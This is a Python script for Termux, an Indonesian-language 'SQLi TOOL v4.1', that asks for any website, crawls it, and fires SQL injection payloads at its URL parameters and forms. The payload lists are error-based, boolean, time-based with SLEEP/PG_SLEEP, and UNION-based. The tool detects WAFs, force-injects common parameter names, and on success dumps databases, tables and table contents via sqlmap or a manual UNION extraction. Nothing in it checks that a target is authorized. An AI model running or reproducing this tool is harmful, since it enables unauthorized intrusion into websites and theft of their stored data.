#!/data/data/com.termux/files/usr/bin/python
"""
============================================
  SQLi TOOL v4.1 — Interaktif + Progress Bar
  1. Masukkan website
  2. Pilih mode scan (biasa / teliti)
  3. Kalau vuln -> dump database
============================================
Jalankan: python sqli_tool.py
"""

import os
import re
import sys
import time
import shutil
import subprocess
import threading
from collections import deque
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse, urljoin

try:
    import requests
    from bs4 import BeautifulSoup
except ImportError:
    print("[!] Jalankan dulu: pip install requests beautifulsoup4")
    sys.exit(1)

import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ============ KONFIGURASI ============
TIMEOUT = 10
DELAY = 0.2
USER_AGENT = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
              "AppleWebKit/537.36 Chrome/120.0 Safari/537.36")

SQL_ERRORS = [
    ("MySQL",      r"you have an error in your sql syntax|warning.*mysql|mysql_fetch|"
                   r"mysqli?_|unterminated|supplied argument is not a valid mysql"),
    ("PostgreSQL", r"postgresql.*error|warning.*pg_|valid postgresql result|pg_query"),
    ("MSSQL",      r"microsoft sql server|odbc.*driver|unclosed quotation|sqlsrv"),
    ("Oracle",     r"ora-\d{4,5}|oracle.*error|quoted string not properly terminated"),
    ("SQLite",     r"sqlite3?\.|unrecognized token|sqlite_exception|sqlite_query"),
    ("Generic",    r"sql syntax|syntax error.*query|sql error|warning.*sql"),
]

WAF_SIGNATURES = [
    ("Cloudflare",  r"cloudflare|cf-ray"),
    ("ModSecurity", r"mod_security|modsecurity"),
    ("Sucuri",      r"sucuri"),
    ("Imperva",     r"incapsula|imperva"),
]

ERROR_PAYLOADS_MODE_BIASA = ["'", '"', "1'", "')", "'--"]
ERROR_PAYLOADS_MODE_TELITI = [
    "'", '"', "'", "')", "'))", "1'", "1\"", "'--", "\"--", "`", "\\", "%",
    "' OR '1", "' OR 1-- -", "1' ORDER BY 1-- -", "1 UNION SELECT NULL-- -",
    "' UNION SELECT NULL,NULL-- -", "admin'-- -", "';--", "1 OR '1'='1",
]

BOOLEAN_PAIRS = [
    ("' OR '1'='1", "' OR '1'='2"),
    ("' AND 1=1-- -", "' AND 1=2-- -"),
    ("1 AND 1=1", "1 AND 1=2"),
]

FORCED_PARAMS = ["id", "page", "p", "cat", "kategori", "view", "news",
                 "artikel", "id_berita", "nid", "post", "item"]

TIME_PAYLOADS = ["' AND SLEEP({t})-- -", "1 AND SLEEP({t})", "' || PG_SLEEP({t})-- -"]

lock = threading.Lock()
found_vulns = []
stop_scan = threading.Event()


def log(msg):
    with lock:
        sys.stdout.write("\r" + " " * 80 + "\r")
        print(msg)


def progress_bar(sudah, total, prefix="Progress", panjang=30):
    if total == 0:
        persen, filled = 100, panjang
    else:
        persen = min(100, int(sudah * 100 / total))
        filled = int(panjang * sudah // total)
    bar = "█" * filled + "░" * (panjang - filled)
    with lock:
        sys.stdout.write(f"\r{prefix}: |{bar}| {persen:3d}% ({sudah}/{total})")
        sys.stdout.flush()
        if sudah >= total:
            sys.stdout.write("\n")
            sys.stdout.flush()


def fetch(url, method="GET", data=None):
    try:
        headers = {"User-Agent": USER_AGENT, "Accept": "*/*"}
        if method == "POST":
            return requests.post(url, data=data, headers=headers,
                                 timeout=TIMEOUT, verify=False)
        return requests.get(url, headers=headers, timeout=TIMEOUT,
                            verify=False, allow_redirects=True)
    except requests.RequestException:
        return None


def set_param(url, param, value):
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query))
    params[param] = value
    return urlunparse(parsed._replace(query=urlencode(params)))


def extract_dbms(text):
    for dbms, sig in SQL_ERRORS:
        if re.search(sig, text, re.I):
            return dbms
    return None


def detect_waf(url):
    if not parse_qsl(urlparse(url).query):
        return None
    first = list(dict(parse_qsl(urlparse(url).query)))[0]
    r = fetch(set_param(url, first, "'\"<>"))
    if r is not None:
        blob = (str(r.headers) + r.text[:3000]).lower()
        for name, sig in WAF_SIGNATURES:
            if re.search(sig, blob):
                return name
        if r.status_code in (403, 406, 429):
            return "Unknown"
    return None


def crawl(start_url, depth, max_urls):
    domain = urlparse(start_url).netloc
    queue = deque([(start_url.rstrip('/') + '/', 0)])
    visited = set()
    urls_with_params = []
    forms = []

    progress_bar(0, max_urls, prefix="Crawling")
    while queue and len(visited) < max_urls and not stop_scan.is_set():
        url, d = queue.popleft()
        if url in visited:
            continue
        visited.add(url)
        r = fetch(url)
        if r is not None:
            soup = BeautifulSoup(r.text, "html.parser")
            for a in soup.find_all("a", href=True):
                link = urljoin(url, a["href"].split("#")[0])
                p = urlparse(link)
                if p.netloc != domain or p.scheme not in ("http", "https"):
                    continue
                if p.query and link not in urls_with_params:
                    urls_with_params.append(link)
                if d < depth and link not in visited:
                    queue.append((link, d + 1))
            for form in soup.find_all("form"):
                action = urljoin(url, form.get("action", "") or url)
                method = form.get("method", "get").lower()
                inputs = {i.get("name"): i.get("value", "1")
                          for i in form.find_all("input") if i.get("name")}
                if inputs:
                    forms.append({"url": action, "method": method, "data": inputs})
        progress_bar(len(visited), max_urls, prefix="Crawling")
        time.sleep(DELAY)
    return urls_with_params, forms


def test_error(url, param, payloads):
    for payload in payloads:
        if stop_scan.is_set():
            return None
        r = fetch(set_param(url, param, payload))
        if r is not None:
            dbms = extract_dbms(r.text)
            if dbms:
                return ("Error-Based", payload, dbms)
        time.sleep(DELAY)
    return None


def test_boolean(url, param, baseline):
    if baseline is None:
        return None
    b_len = len(baseline.text)
    for true_p, false_p in BOOLEAN_PAIRS:
        if stop_scan.is_set():
            return None
        t = fetch(set_param(url, param, true_p))
        f = fetch(set_param(url, param, false_p))
        if t and f:
            lt, lf = len(t.text), len(f.text)
            if lt != lf and abs(lt - lf) > max(10, b_len * 0.1):
                if abs(lt - b_len) < abs(lf - b_len):
                    return ("Boolean-Based", f"{true_p} / {false_p}", "Unknown")
        time.sleep(DELAY)
    return None


def test_time(url, param, delay_time=5):
    for fmt in TIME_PAYLOADS:
        if stop_scan.is_set():
            return None
        payload = fmt.format(t=delay_time)
        start = time.time()
        r = fetch(set_param(url, param, payload))
        if r is not None and (time.time() - start) >= delay_time - 1:
            start2 = time.time()
            fetch(set_param(url, param, payload))
            if (time.time() - start2) >= delay_time - 1:
                return ("Time-Based", payload, "Unknown")
        time.sleep(DELAY)
    return None


def test_form(form):
    log(f"    [*] Menguji form: {form['url'][:70]} ({form['method'].upper()})")
    data = dict(form["data"])
    for field in list(data.keys()):
        for payload in ["'", "' OR '1'='1", "' OR SLEEP(5)-- -"]:
            if stop_scan.is_set():
                return
            td = dict(data)
            td[field] = payload
            if "SLEEP" in payload:
                start = time.time()
                r = fetch(form["url"], form["method"].upper(), td)
                if r is not None and (time.time() - start) >= 4.5:
                    found_vulns.append({"url": form["url"], "param": f"{field} (form)",
                                        "method": "Time-Based", "payload": payload,
                                        "dbms": "Unknown"})
                    log(f"    [+] VULNERABLE! field='{field}' payload={payload}")
                    return
            else:
                r = fetch(form["url"], form["method"].upper(), td)
                if r is not None:
                    dbms = extract_dbms(r.text)
                    if dbms:
                        found_vulns.append({"url": form["url"], "param": f"{field} (form)",
                                            "method": "Form-Error", "payload": payload,
                                            "dbms": dbms})
                        log(f"    [+] VULNERABLE! field='{field}' payload={payload} DBMS~{dbms}")
                        return
            time.sleep(DELAY)


def scan_url(url, params, mode, counter, total):
    baseline = fetch(url)
    waf = detect_waf(url)
    if waf:
        log(f"    [!] WAF terdeteksi: {waf}")

    error_payloads = (ERROR_PAYLOADS_MODE_TELITI if mode == "teliti"
                      else ERROR_PAYLOADS_MODE_BIASA)
    use_boolean = (mode == "teliti")
    use_time = (mode == "teliti")

    for param in params:
        if stop_scan.is_set():
            return
        log(f"    [*] Menguji parameter: {param}")
        results = []
        jobs = [threading.Thread(target=lambda: results.append(test_error(url, param, error_payloads)))]
        if use_boolean:
            jobs.append(threading.Thread(target=lambda: results.append(test_boolean(url, param, baseline))))
        if use_time:
            jobs.append(threading.Thread(target=lambda: results.append(test_time(url, param))))
        for j in jobs:
            j.start()
        for j in jobs:
            j.join()
        for res in results:
            if res:
                method, payload, dbms = res
                log(f"    [+] VULNERABLE! [{method}] param='{param}' payload={payload} DBMS~{dbms}")
                found_vulns.append({"url": url, "param": param,
                                    "method": method, "payload": payload, "dbms": dbms})
                return
    counter[0] += 1
    progress_bar(counter[0], total, prefix="Scanning")


def cari_sqlmap():
    path = shutil.which("sqlmap")
    if path:
        return [path]
    if os.path.exists("sqlmap.py"):
        return [sys.executable, "sqlmap.py"]
    return None


def dump_dengan_sqlmap(url, param):
    cmd = cari_sqlmap()
    if cmd is None:
        log("[!] sqlmap tidak ditemukan di sistem.")
        log("    Install: pkg install sqlmap (Termux) | sudo apt install sqlmap (Linux)")
        return False
    full_cmd = cmd + ["-u", url, "-p", param, "--batch", "--dbs", "--threads=3"]
    log(f"[*] Menjalankan: {' '.join(full_cmd)}\n")
    try:
        subprocess.run(full_cmd)
    except Exception as e:
        log(f"[!] Gagal menjalankan sqlmap: {e}")
        return False
    return True


def dump_manual(url, param):
    log(f"\n[*] Dump manual (error-based sederhana) di {url}")
    dbms = "Generic"
    for payload in ERROR_PAYLOADS_MODE_BIASA:
        r = fetch(set_param(url, param, payload))
        if r:
            d = extract_dbms(r.text)
            if d:
                dbms = d
                break

    templates = [
        "' ORDER BY {n}-- -",
        "' UNION SELECT {cols},version()-- -",
        "' UNION SELECT {cols},version(),database()-- -",
        "' UNION SELECT {cols},version(),database(),user()-- -",
    ] if dbms in ("MySQL", "Generic") else [
        "' ORDER BY {n}-- -",
        "' UNION SELECT {cols},version()-- -",
    ]

    jumlah_kolom = None
    max_coba = 15
    progress_bar(0, max_coba, prefix="Cari kolom")
    for n in range(1, max_coba + 1):
        if stop_scan.is_set():
            return
        payload = templates[0].format(n=n)
        r = fetch(set_param(url, param, payload))
        progress_bar(n, max_coba, prefix="Cari kolom")
        if r is None:
            continue
        teks = r.text.lower()
        if not re.search(r"unknown column|order by|used select|error", teks):
            jumlah_kolom = n
            break
        time.sleep(DELAY)

    if jumlah_kolom is None:
        log("[!] Tidak bisa menentukan jumlah kolom (UNION mungkin tidak didukung).")
        return

    log(f"[✓] Jumlah kolom terdeteksi: {jumlah_kolom}")
    cols = ",".join(["NULL"] * (jumlah_kolom - 1))

    for tmpl in templates[1:]:
        payload = tmpl.format(cols=cols)
        r = fetch(set_param(url, param, payload))
        if r is None:
            continue
        m = re.search(r"(\d+\.\d+\.\d+[-\w]*)", r.text)
        m2 = re.search(r"([a-zA-Z0-9_]+_[a-zA-Z0-9_]+)", r.text)
        if m:
            log(f"[✓] Versi DB  : {m.group(1)}")
        if tmpl.count(",") >= 2 and m2:
            log(f"[✓] Database : {m2.group(1)}")
        time.sleep(DELAY)
    log("[i] Untuk dump penuh (tabel, kolom, data), gunakan sqlmap.")


def tahap_dump():
    if not found_vulns:
        return
    print("\n" + "=" * 55)
    print("  TAHAP 3 — DUMP DATA")
    print("=" * 55)
    print("[i] Celah yang ditemukan:")
    for i, v in enumerate(found_vulns, 1):
        print(f"   {i}. {v['url'][:70]} | param: {v['param']} | {v['method']}")
    try:
        pilih = int(input("\n[?] Pilih celah untuk dump (nomor): "))
        v = found_vulns[pilih - 1]
    except (ValueError, IndexError):
        log("[!] Pilihan tidak valid, pakai celah pertama.")
        v = found_vulns[0]

    url, param = v["url"], v["param"].replace(" (form)", "")
    print("\n  Metode dump:")
    print("  1. sqlmap (lengkap, recommended)")
    print("  2. Manual (ringan, tanpa sqlmap)")
    metode = input("[?] Pilih metode (1/2): ").strip()

    if metode == "2":
        dump_manual(url, param)
    else:
        ok = dump_dengan_sqlmap(url, param)
        if ok:
            dbs = input("\n[?] Mau dump tabel dari database tertentu? "
                        "(ketik nama db, kosongkan untuk skip): ").strip()
            if dbs:
                cmd = cari_sqlmap()
                if cmd:
                    subprocess.run(cmd + ["-u", url, "-p", param, "--batch",
                                          "-D", dbs, "--tables", "--threads=3"])
                tabel = input("[?] Dump isi tabel? (ketik nama tabel, kosongkan untuk skip): ").strip()
                if tabel:
                    subprocess.run(cmd + ["-u", url, "-p", param, "--batch",
                                          "-D", dbs, "-T", tabel, "--dump", "--threads=3"])


def banner():
    print(r"""
  ____  ____  _  _  ____  ____   _    ____  ____  ____
 / ___)(_  _)( \( )/ ___)(_  _) / \  (  _ \(  _ \(  _ )
 \___ \  )(   )  ( \___ \  )(  / _ \  ) _ < ) _ < ) U (
 (____/ (__) (_)\_)(____/ (__)(_)_(_)(____/(____/(____/
     SQLi TOOL v4.1 — Scan & Dump Database
""")


def main():
    banner()
    while True:
        target = input("[1] Masukkan website: ").strip()
        if not target:
            print("[!] Jangan kosong!")
            continue
        if not target.startswith("http"):
            target = "http://" + target
        r = fetch(target)
        if r is not None:
            print(f"[✓] Website bisa diakses (status {r.status_code})")
            break
        print("[!] Website tidak bisa diakses, coba lagi.")

    print("\n[2] Pilih mode scan:")
    print("    1. Mode Biasa   -> cepat, payload dasar")
    print("    2. Mode Teliti  -> lambat, payload lengkap + boolean + time-based")
    mode_input = input("[?] Pilih mode (1/2): ").strip()
    mode = "teliti" if mode_input == "2" else "biasa"

    if mode == "biasa":
        depth, max_urls = 2, 30
    else:
        depth, max_urls = 3, 60
    print(f"[*] Mode: {mode.upper()} | depth={depth} | max halaman={max_urls}\n")

    start = time.time()
    try:
        urls, forms = crawl(target, depth, max_urls)
        log(f"\n[✓] Crawl selesai: {len(urls)} URL berparameter, {len(forms)} form.")

        total_tahap = len(urls) + (len(FORCED_PARAMS) if not found_vulns else 0) + len(forms)
        counter = [0]
        progress_bar(0, total_tahap, prefix="Scanning")

        for url in urls:
            if stop_scan.is_set() or found_vulns:
                break
            log(f"\n[=] Uji URL: {url[:80]}")
            params = [k for k, _ in parse_qsl(urlparse(url).query)]
            scan_url(url, params, mode, counter, total_tahap)

        if not found_vulns and not stop_scan.is_set():
            log("\n[*] Paksa-inject parameter umum di halaman utama...")
            base = target.rstrip('/') + "/"
            home = fetch(base)
            for fp in FORCED_PARAMS:
                if stop_scan.is_set() or found_vulns:
                    break
                test_url = f"{base}?{fp}=1"
                r = fetch(test_url)
                if r and home and abs(len(r.text) - len(home.text)) > 50:
                    log(f"\n[=] Uji URL: {test_url[:80]}")
                    scan_url(test_url, [fp], mode, counter, total_tahap)

        if not found_vulns and not stop_scan.is_set():
            for form in forms:
                if stop_scan.is_set() or found_vulns:
                    break
                test_form(form)
                counter[0] += 1
                progress_bar(counter[0], total_tahap, prefix="Scanning")

    except KeyboardInterrupt:
        print("\n[!] Dihentikan...")
        stop_scan.set()

    durasi = time.time() - start
    print("\n" + "=" * 55)
    if found_vulns:
        print(f"[✓✓] {len(found_vulns)} CELAH SQLi DITEMUKAN! ({durasi:.1f}s)")
        for v in found_vulns:
            print(f"    -> {v['url'][:70]}")
            print(f"       param: {v['param']} | metode: {v['method']} | DBMS~{v['dbms']}")
        lanjut = input("\n[?] Lanjut ke tahap dump data? (y/n): ").strip().lower()
        if lanjut == "y":
            tahap_dump()
    else:
        print(f"[✓] Scan selesai ({durasi:.1f}s). Tidak ada celah terdeteksi.")
        print("    Situs kemungkinan sudah aman / pakai WAF.")
    print("=" * 55)

    lagi = input("\n[?] Scan website lain? (y/n): ").strip().lower()
    if lagi == "y":
        found_vulns.clear()
        stop_scan.clear()
        print("\n" * 2)
        main()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Keluar.")
